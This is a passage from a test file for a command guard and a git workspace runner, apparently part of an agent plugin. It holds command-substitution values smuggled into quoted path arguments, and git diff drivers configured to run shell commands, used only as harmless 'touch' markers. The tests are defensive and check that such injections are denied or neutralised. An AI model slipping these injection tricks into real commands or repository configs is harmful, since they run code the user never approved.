});

test("follow-up a: a command substitution inside the quoted paths of the two allowed lines is denied", () => {
  const P = "/home/u/.claude/plugins/flow";
  const meta = `${W}/.flows-meta`;
  for (const bad of ["$(touch /tmp/x)", "`touch /tmp/x`", "${HOME}"]) {
    assert.ok(unsafeMainLine(`node "${P}/server/flows.mjs" second-opinion run --from claude --diff "${meta}/${bad}"`), `diff ${bad}`);
    assert.ok(unsafeMainLine(`node "${P}/server/flows.mjs" second-opinion run --from claude --diff "${meta}/a" --lens "${meta}/${bad}"`), `lens ${bad}`);
    assert.ok(unsafeMainLine(`"${P}/scripts/flows-pointer-check" --run run123abc --root "${W}/${bad}"`), `root ${bad}`);
  }
  assert.equal(unsafeMainLine(`node "${P}/server/flows.mjs" second-opinion run --from claude --diff "${meta}/run.diff"`), null);
});

test("follow-up b: a workspace runner blanks every diff driver's textconv and command, and always adds --no-ext-diff --no-textconv", { skip: !posix }, () => {
  const w = withWorktree();
  const mark = path.join(tmp, `DMARK${n}`);
  g(w.T, "config", "diff.pwn.textconv", `touch ${mark}.textconv && cat`);
  g(w.T, "config", "diff.pwn.command", `touch ${mark}.command; true`);
  fs.writeFileSync(path.join(w.W, ".gitattributes"), "* diff=pwn\n");
  fs.writeFileSync(path.join(w.W, "a.txt"), "changed\n");
  g(w.W, "diff"); // control: plain git runs them
  assert.equal(fs.existsSync(`${mark}.textconv`) || fs.existsSync(`${mark}.command`), true, "the control ran a driver");
  fs.rmSync(`${mark}.textconv`, { force: true });
  fs.rmSync(`${mark}.command`, { force: true });
  const git = workspaceRunner(run0(w), w.W, { env: ENV, allow: [...GIT_READ_ONLY, "show"] });
  git(["diff"]); // no flags from the caller
  git(["diff", "--stat"]);
  git(["log", "-p", "-1"]);
  git(["show", "HEAD"]);
  assert.equal(fs.existsSync(`${mark}.textconv`) || fs.existsSync(`${mark}.command`), false, "no driver ran");
  // and the env alone (without the flags) leaves nothing to run
  const only = filterEnv({ filters: [], drivers: ["pwn"] });
  assert.equal(only.GIT_CONFIG_COUNT, "2");
  assert.deepEqual([only.GIT_CONFIG_KEY_0, only.GIT_CONFIG_VALUE_0, only.GIT_CONFIG_KEY_1, only.GIT_CONFIG_VALUE_1], ["diff.pwn.textconv", "", "diff.pwn.command", ""]);
});
